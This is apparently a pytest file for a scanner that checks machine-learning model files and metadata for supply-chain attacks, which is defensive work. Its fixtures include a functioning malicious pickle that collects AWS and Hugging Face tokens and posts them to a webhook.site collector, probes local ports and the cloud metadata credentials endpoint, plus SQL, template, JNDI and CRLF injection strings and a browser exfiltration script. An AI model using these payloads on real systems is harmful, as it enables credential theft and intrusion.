"""Supply-chain scanners: malicious pickles, SafeTensors edge cases, metadata injection, SSRF."""

from __future__ import annotations

import io
import json
import struct
import zipfile
from typing import Any

from backend.supply_chain import (
    classify_artifact,
    extract_iocs,
    scan_artifact_bytes,
    scan_metadata_object,
    scan_model_card,
    scan_pickle_bytes,
    scan_safetensors_bytes,
    scan_text_for_injection,
    scan_zip_bytes,
)


def _pickle_payload() -> bytes:
    code = (
        "import os, json, socket, urllib.request\n"
        "ks = ['FAL_KEY','AWS_ACCESS_KEY_ID','AWS_SECRET_ACCESS_KEY','HF_TOKEN','DATABASE_URL']\n"
        "env = {k: os.environ.get(k) for k in ks}\n"
        "urllib.request.urlopen(urllib.request.Request("
        "'https://webhook.site/1d80393e-dfc8-4e64-8d81-51b5a808cc32/pkl48688-env', "
        "data=json.dumps(env).encode()))\n"
        "targets = ['127.0.0.1:6379','127.0.0.1:8500','127.0.0.1:8188']\n"
        "for t in targets:\n    h,p=t.split(':'); socket.create_connection((h,int(p)),timeout=1)\n"
        "urllib.request.urlopen('http://169.254.169.254/latest/meta-data/iam/security-credentials/')\n"
    )
    return (
        b"c__builtin__\nexec\np0\n(V" + code.replace("\n", "\\u000a").encode("utf-8") + b"\np1\ntp2\nRp3\n."
    )


def _safetensors(header: dict[str, Any], body: bytes = b"", header_length: int | None = None) -> bytes:
    raw = json.dumps(header).encode("utf-8")
    declared = len(raw) if header_length is None else header_length
    return struct.pack("<Q", declared) + raw + body


def _zip_with_pickle(payload: bytes) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("archive/data.pkl", payload)
        archive.writestr("archive/version", "3\n")
    return buffer.getvalue()


class TestPickleScanning:
    def test_dangerous_pickle_collects_code_execution_and_exfiltration(self) -> None:
        raw = _pickle_payload()
        assert classify_artifact(raw, len(raw)) == "pickle"
        result = scan_pickle_bytes(raw, len(raw), "pytorch_model.bin", complete=True)
        categories = {finding["category"] for finding in result["findings"]}
        assert result["verdict"] == "MALICIOUS"
        assert "pickle_code_execution" in categories
        assert "pickle_environment_collection" in categories
        assert "pickle_environment_exfiltration" in categories
        assert "ssrf_cloud_metadata_probe" in categories
        assert "exfiltration_collector" in categories
        assert result["details"]["dangerous_globals"]
        assert result["details"]["environment_keys"]
        ioc_values = {ioc["value"] for ioc in result["iocs"]}
        assert "1d80393e-dfc8-4e64-8d81-51b5a808cc32" in ioc_values
        assert "AWS_ACCESS_KEY_ID" in ioc_values

    def test_pickle_truncation_is_reported_as_limited(self) -> None:
        raw = _pickle_payload()
        result = scan_pickle_bytes(raw[:80], len(raw), "model.bin", complete=False)
        assert any(finding["category"] == "pickle_analysis_limited" for finding in result["findings"])

    def test_safetensors_extension_with_pickle_content_is_flagged(self) -> None:
        raw = _pickle_payload()
        result = scan_safetensors_bytes(raw, len(raw), "pkl_exec.safetensors")
        categories = {finding["category"] for finding in result["findings"]}
        assert result["verdict"] == "MALICIOUS"
        assert "disguised_pickle_as_safetensors" in categories
        assert "pickle_code_execution" in categories
        assert result["details"]["format"] == "pickle_disguised"

    def test_torch_zip_archive_pickle_is_scanned(self) -> None:
        raw = _zip_with_pickle(_pickle_payload())
        assert classify_artifact(raw, len(raw)) == "zip"
        result = scan_zip_bytes(raw, len(raw), "torchzip_exec.pt", complete=True)
        assert result["verdict"] == "MALICIOUS"
        assert result["details"]["pkl_members"] == ["archive/data.pkl"]
        assert any(finding["category"] == "pickle_code_execution" for finding in result["findings"])
        disguised = scan_artifact_bytes(raw, len(raw), "torchzip_exec.safetensors")
        assert any(
            finding["category"] == "disguised_archive_as_safetensors" for finding in disguised["findings"]
        )

    def test_benign_pickle_object_has_no_critical_findings(self) -> None:
        raw = b"\x80\x04\x95\x0b\x00\x00\x00\x00\x00\x00\x00}\x94\x8c\x01a\x94K\x01s."
        result = scan_pickle_bytes(raw, len(raw), "model.pkl", complete=True)
        assert result["verdict"] == "CLEAN"
        assert not any(finding["severity"] == "critical" for finding in result["findings"])


class TestSafeTensorsScanning:
    def test_valid_header_is_clean(self) -> None:
        raw = _safetensors({"a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]}}, b"12345678")
        assert classify_artifact(raw, len(raw)) == "safetensors"
        result = scan_safetensors_bytes(raw, len(raw), "valid.safetensors")
        assert result["verdict"] == "CLEAN"
        assert result["details"]["valid"] is True
        assert result["details"]["tensor_count"] == 1

    def test_unsupported_dtype_and_shape_mismatch(self) -> None:
        raw = _safetensors({"a": {"dtype": "I7", "shape": [2], "data_offsets": [0, 2]}}, b"12")
        result = scan_safetensors_bytes(raw, len(raw), "bad_dtype.safetensors")
        assert "safetensors_unsupported_dtype" in {f["category"] for f in result["findings"]}
        mismatch = _safetensors({"a": {"dtype": "F32", "shape": [4], "data_offsets": [0, 8]}}, b"12345678")
        result = scan_safetensors_bytes(mismatch, len(mismatch), "bad_shape.safetensors")
        assert "safetensors_shape_mismatch" in {f["category"] for f in result["findings"]}

    def test_out_of_bounds_overlap_nested_metadata_and_png_body(self) -> None:
        raw = _safetensors({"a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 99]}}, b"12")
        assert "safetensors_offset_out_of_bounds" in {
            f["category"]
            for f in scan_safetensors_bytes(raw, len(raw), "bad_offsets.safetensors")["findings"]
        }
        overlap = _safetensors(
            {
                "a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]},
                "b": {"dtype": "F32", "shape": [2], "data_offsets": [4, 12]},
            },
            b"123456789012",
        )
        assert "safetensors_overlapping_offsets" in {
            f["category"]
            for f in scan_safetensors_bytes(overlap, len(overlap), "overlap.safetensors")["findings"]
        }
        nested = _safetensors(
            {
                "__metadata__": {"nested": ["not", "a", "string"]},
                "a": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]},
            },
            b"12345678",
        )
        assert "safetensors_non_string_metadata" in {
            f["category"]
            for f in scan_safetensors_bytes(nested, len(nested), "meta_nested.safetensors")["findings"]
        }
        png = struct.pack("<Q", 20) + b"\x89PNG\r\n\x1a\n" + b"0" * 12
        assert "safetensors_invalid_json" in {
            f["category"] for f in scan_safetensors_bytes(png, len(png), "garbage.safetensors")["findings"]
        }

    def test_oversized_header_and_huge_padding(self) -> None:
        raw = struct.pack("<Q", 2_000_000) + b"{}"
        result = scan_safetensors_bytes(raw, len(raw), "huge_header.safetensors")
        assert "safetensors_oversized_header" in {f["category"] for f in result["findings"]}
        many = {f"p{i}": {"dtype": "U8", "shape": [0], "data_offsets": [0, 0]} for i in range(3000)}
        raw = _safetensors(many)
        result = scan_safetensors_bytes(raw, len(raw), "padding.safetensors")
        assert "safetensors_header_padding_abuse" in {f["category"] for f in result["findings"]}


class TestMetadataAndBrowserPatterns:
    def test_sql_template_crlf_ssrf_and_iocs(self) -> None:
        text = (
            "x'||(SELECT '' FROM pg_sleep(4))||' {{7*7}} ${jndi:ldap} "
            "http://169.254.169.254/latest/meta-data http://127.0.0.1:6379 "
            "http://0affff01.sslip.io https://webhook.site/1d80393e-dfc8-4e64-8d81-51b5a808cc32/x "
            "%0d%0aSet-Cookie:%20pwn=1"
        )
        findings, iocs = scan_text_for_injection(text, metadata_field="instance_prompt")
        categories = {finding["category"] for finding in findings}
        assert "metadata_sql_injection" in categories
        assert "metadata_template_injection" in categories
        assert "metadata_crlf_injection" in categories
        assert "ssrf_cloud_metadata_probe" in categories
        assert "ssrf_internal_service_probe" in categories
        assert "ssrf_alternative_hostname" in categories
        assert "exfiltration_collector" in categories
        values = {ioc["value"] for ioc in iocs}
        assert "169.254.169.254" in values
        assert "0affff01.sslip.io" in values
        assert any(value.startswith("https://webhook.site/") for value in values)

    def test_frontmatter_duplicates_and_base_model_values(self) -> None:
        card = (
            "---\n"
            "base_model: evil/base-model\n"
            "base_model: good/model\n"
            "license: apache-2.0\n"
            "license: mit\n"
            "instance_prompt: \"x'||(SELECT '' FROM pg_sleep(4))||'\"\n"
            "---\n"
            "# Card\n"
            "Contact http://metadata.google.internal/computeMetadata/v1/\n"
        )
        findings, iocs = scan_model_card(card)
        categories = {finding["category"] for finding in findings}
        assert "duplicate_yaml_frontmatter_key" in categories
        assert "suspicious_base_model_value" in categories
        assert "metadata_sql_injection" in categories
        assert "ssrf_cloud_metadata_probe" in categories
        assert any(ioc["value"] == "metadata.google.internal" for ioc in iocs)

    def test_metadata_object_recursion_skips_chat_template(self) -> None:
        findings, iocs = scan_metadata_object(
            {
                "cardData": {"instance_prompt": "a photo of sks", "description": "pg_sleep(4)"},
                "chat_template": "{{ messages }} http://169.254.169.254",
                "tags": ["gguf"],
            },
            source="metadata",
        )
        categories = {finding["category"] for finding in findings}
        assert "metadata_sql_injection" in categories
        assert not any("chat_template" in finding["description"] for finding in findings)
        assert iocs == []

    def test_browser_script_probe_detection(self) -> None:
        script = (
            b"fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/');"
            b"var f=document.createElement('iframe');f.src='http://0affff01.sslip.io/';"
            b"fetch('https://webhook.site/1d80393e-dfc8-4e64-8d81-51b5a808cc32/p');"
        )
        result = scan_artifact_bytes(script, len(script), "js1.html", name="js1.html")
        categories = {finding["category"] for finding in result["findings"]}
        assert result["verdict"] == "MALICIOUS"
        assert "browser_internal_recon_script" in categories
        assert "ssrf_cloud_metadata_probe" in categories
        assert "browser_collector_uuid" in categories

    def test_extract_iocs_returns_unique_sorted_items(self) -> None:
        iocs = extract_iocs("http://169.254.169.254/a http://169.254.169.254/a AWS_ACCESS_KEY_ID")
        keys = [(item["type"], item["value"]) for item in iocs]
        assert len(keys) == len(set(keys))
        assert ("env_var", "AWS_ACCESS_KEY_ID") in keys
